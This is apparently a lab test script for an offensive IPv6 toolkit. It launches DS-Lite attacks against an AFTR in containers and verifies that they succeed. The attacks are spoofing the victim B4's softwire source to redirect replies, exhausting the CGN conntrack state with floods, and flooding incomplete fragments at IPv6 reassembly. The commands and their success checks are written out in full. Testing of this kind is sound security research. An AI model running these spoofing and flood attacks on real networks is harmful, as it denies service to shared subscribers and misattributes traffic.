#!/usr/bin/env bash
# ptjanus6 DS-Lite IMPACT tests (RFC 6333 softwire on plain Linux - no Jool).
#
# For each dslite module: snapshot the live AFTR/B4 kernel state, fire the attack from the
# attacker node, re-snapshot, and assert the documented success signal actually happened on
# a REAL DS-Lite datapath (kernel ipip6 tunnels + CGN NAT44 via iptables MASQUERADE +
# nf_conntrack). This proves effect on a live softwire - not just that the packet is well-formed.
#
# Usage (after `sudo clab deploy -t dslite.clab.yml`):  sudo bash impact.sh
# Runtime ~1.5-2 min: scapy sends each frame on its own socket (~30-40 ms), so the exhaust /
# frag floods (hundreds-to-thousands of frames) dominate the wall time.
set -uo pipefail

LAB=ptjanus6-dslite
P="clab-${LAB}"
on()  { local n=$1; shift; docker exec "${P}-${n}" "$@"; }
onsh(){ local n=$1; shift; docker exec "${P}-${n}" sh -c "$*"; }
onbg(){ local n=$1; shift; docker exec -d "${P}-${n}" "$@"; }
PT="python3 -m ptjanus6"

# DS-Lite addressing (mirrors dslite.clab.yml)
AFTR_V6=2001:db8:a::1          # AFTR softwire concentrator (outer dst)
B4_V6=2001:db8:a::2            # victim B4 softwire endpoint (the OUTER src the attacker forges)
INNER_SRC=192.168.1.100        # customer private IPv4 behind the B4
SERVER_V4=203.0.113.1          # IPv4 server past the AFTR's v4 uplink
CGN_V4=203.0.113.254           # AFTR's public (masqueraded) uplink address

PASS=0; FAIL=0
ok(){ echo "  [PASS] $1"; PASS=$((PASS+1)); }
no(){ echo "  [FAIL] $1"; FAIL=$((FAIL+1)); }

# start a bounded tcpdump capture on a node; $1 node $2 bpf $3 outfile $4 seconds
cap_start(){ local n=$1 bpf=$2 out=$3 secs=$4
             onsh "$n" "rm -f $out"; onbg "$n" sh -c "timeout $secs tcpdump -ln -i eth1 '$bpf' > $out 2>&1"; }

# NOTE: `grep -c` prints the count but EXITS 1 when the count is 0, so a `|| echo 0`
# fallback would double-print ("0\n0"). We pipe through `head -1` (always exit 0, one
# line) and let the caller default an empty result via ${VAR:-0}.
ct_count(){ onsh aftr "conntrack -C 2>/dev/null | head -1"; }
reasm_reqds(){ onsh aftr "grep Ip6ReasmReqds /proc/net/snmp6 | awk '{print \$2}'"; }

echo "== facts =="
AFTR_MAC=$(on aftr cat /sys/class/net/eth1/address | tr -d '\r')
echo "  AFTR ${AFTR_V6} (mac ${AFTR_MAC})  B4 ${B4_V6}  inner-src ${INNER_SRC}  server ${SERVER_V4}  CGN ${CGN_V4}"
echo "  AFTR softwire + NAT:"; on aftr ip -6 tunnel show aftr0 | sed 's/^/    /'
onsh aftr "iptables -t nat -S POSTROUTING | grep MASQUERADE | sed 's/^/    /'"

# ---------------------------------------------------------------- 0. baseline (softwire live)
# Confirm a LEGIT B4->server flow works first, so the spoofed one is a clean delta.
echo "== baseline: legit B4 -> server over the softwire (customer source ${INNER_SRC}) =="
onsh aftr "conntrack -F 2>/dev/null"
cap_start server "icmp" /tmp/base.cap 6
sleep 1
BASE_PING=$(on b4 ping -c2 -W3 -I "$INNER_SRC" "$SERVER_V4" 2>&1 | grep -oE '[0-9]+ received' | grep -oE '^[0-9]+')
sleep 1
BASE_SRV=$(onsh server "grep -c '${CGN_V4} > ${SERVER_V4}' /tmp/base.cap 2>/dev/null | head -1")
echo "  B4 ping received=${BASE_PING}/2 ; server saw ${BASE_SRV} inner echo(es) from the CGN addr ${CGN_V4}"
onsh aftr "conntrack -L 2>/dev/null | grep -E 'icmp.*${INNER_SRC}' | sed 's/^/    ct: /'"
if [ "${BASE_PING:-0}" -ge 1 ] && [ "${BASE_SRV:-0}" -ge 1 ]; then
  ok "softwire datapath live: legit B4 flow decapsulated + NAT44'd to the server and round-tripped"
else no "baseline softwire flow did NOT work - fix the lab before trusting the attack deltas"; fi

# ---------------------------------------------------------------- 1. b4-spoof (headline 5.2)
# Attacker forges the VICTIM B4's IPv6 (${B4_V6}) as the OUTER softwire source. The AFTR,
# which identifies the customer ONLY by that outer source (RFC 6333 6.6, no SAVI), decapsulates,
# runs CGN NAT44, and returns the reply to the REAL B4 -> attribution / MITM.
echo "== dslite b4-spoof (forge victim B4 ${B4_V6} as outer source) =="
onsh aftr "conntrack -F 2>/dev/null"
# (a) TCP-SYN shot: inner packet must EMERGE at the server, and the reply must go to the VICTIM B4.
cap_start server "tcp and port 80" /tmp/spoof-srv.cap 8
cap_start b4     "ip6 proto 4"     /tmp/spoof-b4.cap  8
sleep 1.5
on attacker $PT dslite b4-spoof -i eth1 --attack --i-am-authorized \
   --target "$AFTR_V6" --aftr "$AFTR_V6" --b4 "$B4_V6" \
   --inner-src "$INNER_SRC" --inner-dst "$SERVER_V4" --proto tcp-syn --dport 80 \
   --aftr-mac "$AFTR_MAC" -c 3 >/tmp/spoof.log 2>&1
sleep 2.5
SRV_SYN=$(onsh server "grep -c '${CGN_V4}.40000 > ${SERVER_V4}.80: Flags \\[S\\]' /tmp/spoof-srv.cap 2>/dev/null | head -1")
B4_REPLY=$(onsh b4 "grep -c '${SERVER_V4}.80 > ${INNER_SRC}.40000' /tmp/spoof-b4.cap 2>/dev/null | head -1")
echo "  server inner SYNs from CGN ${CGN_V4}: ${SRV_SYN}"
onsh server "grep '${SERVER_V4}.80' /tmp/spoof-srv.cap 2>/dev/null | head -1 | sed 's/^/    srv: /'"
echo "  encapsulated replies delivered to the VICTIM B4 ${B4_V6}: ${B4_REPLY}"
onsh b4 "grep '${INNER_SRC}.40000' /tmp/spoof-b4.cap 2>/dev/null | head -1 | sed 's/^/    b4 : /'"
if [ "${SRV_SYN:-0}" -ge 1 ]; then
  ok "forged softwire DECAPSULATED+NAT44'd: inner SYN emerged at the server from the CGN addr ${CGN_V4}"
else no "inner packet did NOT emerge at the server - spoof not decapsulated"; fi
if [ "${B4_REPLY:-0}" -ge 1 ]; then
  ok "server's reply returned to the REAL victim B4 ${B4_V6} over the softwire (attribution/MITM, 5.2)"
else no "reply did not return to the victim B4"; fi
# (b) UDP shot: leaves a lingering CGN binding attributed to the spoofed softwire.
on attacker $PT dslite b4-spoof -i eth1 --attack --i-am-authorized \
   --target "$AFTR_V6" --aftr "$AFTR_V6" --b4 "$B4_V6" \
   --inner-src "$INNER_SRC" --inner-dst "$SERVER_V4" --proto udp --dport 53 \
   --aftr-mac "$AFTR_MAC" -c 1 >/dev/null 2>&1
sleep 0.5
if onsh aftr "conntrack -L 2>/dev/null | grep -q 'udp.*src=${INNER_SRC} dst=${SERVER_V4} .*dport=53'"; then
  ok "AFTR gained a CGN conntrack binding attributed to the spoofed softwire:"
  onsh aftr "conntrack -L 2>/dev/null | grep 'udp.*src=${INNER_SRC}.*dport=53' | head -1 | sed 's/^/        /'"
else no "no AFTR conntrack binding for the spoofed softwire"; fi

# ---------------------------------------------------------------- 2. aftr-exhaust (5.1)
# Flood many softwire DNS/UDP flows (distinct inner ports = distinct CGN bindings) through
# the AFTR and watch the shared NAT state table climb sharply.
echo "== dslite aftr-exhaust (flood softwire DNS flows -> AFTR CGN state) =="
onsh aftr "conntrack -F 2>/dev/null"
BEFORE=$(ct_count)
echo "  AFTR conntrack entries BEFORE: ${BEFORE}"
on attacker $PT dslite aftr-exhaust -i eth1 --attack --i-am-authorized \
   --target "$AFTR_V6" --aftr "$AFTR_V6" --b4 "$B4_V6" \
   --inner-src "$INNER_SRC" --resolver "$SERVER_V4" --num 1000 \
   --aftr-mac "$AFTR_MAC" -c 1 >/tmp/exhaust.log 2>&1
grep -iE 'attack:' /tmp/exhaust.log | sed 's/^/    /' 2>/dev/null; on attacker cat /tmp/exhaust.log 2>/dev/null >/dev/null
AFTER=$(ct_count)
echo "  AFTR conntrack entries AFTER : ${AFTER}  (each = one CGN binding holding a port of the shared public IPv4)"
if [ "${AFTER:-0}" -gt 100 ] && [ "${AFTER:-0}" -gt $(( BEFORE + 100 )) ]; then
  ok "AFTR CGN state climbed sharply ${BEFORE}->${AFTER}: the shared port/state pool is being exhausted"
else no "AFTR CGN state did not climb as expected (${BEFORE}->${AFTER})"; fi

# Demonstrative small-scale cap: nf_conntrack_max is NOT writable in the clab netns
# ("Invalid argument"), so to show subscriber-facing DENIAL at small scale we install an
# ARTIFICIAL iptables connlimit cap (a stand-in for the RFC 6888 per-AFTR state budget).
#
# Making this DETERMINISTIC (an earlier version was a false PASS - see below):
#   * The bindings must actually HOLD state up to the cap. The lab server has no DNS listener,
#     so by default it answers every flooded query with an ICMP port-unreachable; that ICMP
#     error both tears UDP bindings down early AND is itself counted by connlimit (mask 0),
#     so the committed table used to pin a few BELOW the cap (e.g. 43-46 < 50) - the cap never
#     fired, yet the fresh flow was declared "refused": a FAIL dressed as PASS. We silence that
#     by silent-dropping udp/53 AT THE SERVER for the duration of this sub-test, so every flooded
#     flow stays UNREPLIED and holds its binding for the full UDP timeout (like flows to a dead
#     resolver). Committed state then pins exactly AT the cap.
#   * We GATE the denial conclusion on the cap ACTUALLY being reached - assert CAPPED >= CAP
#     (state really hit the budget) BEFORE concluding anything about the fresh flow; if the cap
#     was not reached we withhold the conclusion instead of printing a false PASS.
#   * We probe the fresh flow with the SAME protocol the cap counts (UDP/53), from the REAL b4
#     over its own softwire - not an ICMP ping of a different protocol.
echo "  -- demonstrate 'new flow refused' with an ARTIFICIAL state cap (stand-in; see note) --"
CAP=50
onsh server "iptables -I INPUT -p udp --dport 53 -j DROP"   # no ICMP port-unreach -> flooded flows hold state to the cap
onsh aftr "iptables -I FORWARD -m connlimit --connlimit-above ${CAP} --connlimit-mask 0 -j DROP; conntrack -F 2>/dev/null"
on attacker $PT dslite aftr-exhaust -i eth1 --attack --i-am-authorized \
   --target "$AFTR_V6" --aftr "$AFTR_V6" --b4 "$B4_V6" \
   --inner-src "$INNER_SRC" --resolver "$SERVER_V4" --num 400 \
   --aftr-mac "$AFTR_MAC" -c 1 >/dev/null 2>&1
CAPPED=$(ct_count)
echo "  with cap=${CAP}: AFTR state pinned at ${CAPPED} (budget=${CAP}; cap reached: $([ "${CAPPED:-0}" -ge "${CAP}" ] && echo yes || echo NO))"
# Fresh legit B4 flow, SAME protocol the cap counts (UDP/53), from the REAL b4 over its softwire.
cap_start server "udp and port 53" /tmp/refused.cap 6
sleep 1
on b4 python3 -c "
from scapy.layers.inet import IP, UDP
from scapy.layers.dns import DNS, DNSQR
from scapy.sendrecv import send
send(IP(src='${INNER_SRC}', dst='${SERVER_V4}')/UDP(sport=51515, dport=53)/DNS(rd=1, qd=DNSQR(qname='fresh.example.com')), verbose=0)
" >/dev/null 2>&1
sleep 2
REF_SRV=$(onsh server "grep -c '${CGN_V4}.51515 > ${SERVER_V4}.53' /tmp/refused.cap 2>/dev/null | head -1")
echo "  fresh legit B4 UDP/53 flow (sport 51515) that reached the server past the cap: ${REF_SRV:-0}"
# GATE: only conclude 'refused' when the cap was truly reached; otherwise withhold (no false PASS).
if [ "${CAPPED:-0}" -lt "${CAP}" ]; then
  no "cap was NOT reached (${CAPPED} < ${CAP}): denial conclusion withheld to avoid a false PASS"
elif [ "${REF_SRV:-1}" -eq 0 ]; then
  ok "cap reached (${CAPPED} >= ${CAP}) AND the fresh legit B4 UDP/53 flow is REFUSED: subscriber-facing denial once the AFTR state budget is exhausted (cap=${CAP} stand-in for nf_conntrack_max / RFC 6888)"
else
  no "cap reached (${CAPPED} >= ${CAP}) but the fresh same-protocol flow still passed (server saw=${REF_SRV})"
fi
onsh aftr "iptables -D FORWARD -m connlimit --connlimit-above ${CAP} --connlimit-mask 0 -j DROP 2>/dev/null; conntrack -F 2>/dev/null"
onsh server "iptables -D INPUT -p udp --dport 53 -j DROP 2>/dev/null"

# ---------------------------------------------------------------- 3. softwire-frag (5.3)
# Flood incomplete first fragments (M=1, nh=4) of outer-IPv6 softwire packets at the AFTR;
# each enters the AFTR's IPv6 reassembly path and ties up a buffer until it times out.
echo "== dslite softwire-frag (flood incomplete first fragments -> AFTR reassembly) =="
NUM_FRAG=800
R_BEFORE=$(reasm_reqds)
echo "  AFTR Ip6ReasmReqds BEFORE: ${R_BEFORE}"
on attacker $PT dslite softwire-frag -i eth1 --attack --i-am-authorized \
   --target "$AFTR_V6" --aftr "$AFTR_V6" --b4 "$B4_V6" \
   --inner-src "$INNER_SRC" --inner-dst "$SERVER_V4" --num "$NUM_FRAG" --size 1280 \
   --aftr-mac "$AFTR_MAC" -c 1 >/tmp/frag.log 2>&1
sleep 1
R_AFTER=$(reasm_reqds)
echo "  AFTR Ip6ReasmReqds AFTER : ${R_AFTER}   (sent ${NUM_FRAG} incomplete first fragments)"
onsh aftr "grep -E 'Ip6ReasmReqds|Ip6ReasmFails|Ip6ReasmTimeout' /proc/net/snmp6 | sed 's/^/    /'"
DELTA=$(( ${R_AFTER:-0} - ${R_BEFORE:-0} ))
if [ "$DELTA" -ge $(( NUM_FRAG * 8 / 10 )) ]; then
  ok "AFTR IPv6 reassembly engaged: Ip6ReasmReqds climbed by ${DELTA} (~${NUM_FRAG} incomplete datagrams buffered)"
else no "AFTR reassembly counters did not climb as expected (delta=${DELTA})"; fi

echo ""
echo "==================== DS-LITE IMPACT RESULTS: ${PASS} passed, ${FAIL} failed ===================="
exit $(( FAIL > 0 ? 1 : 0 ))
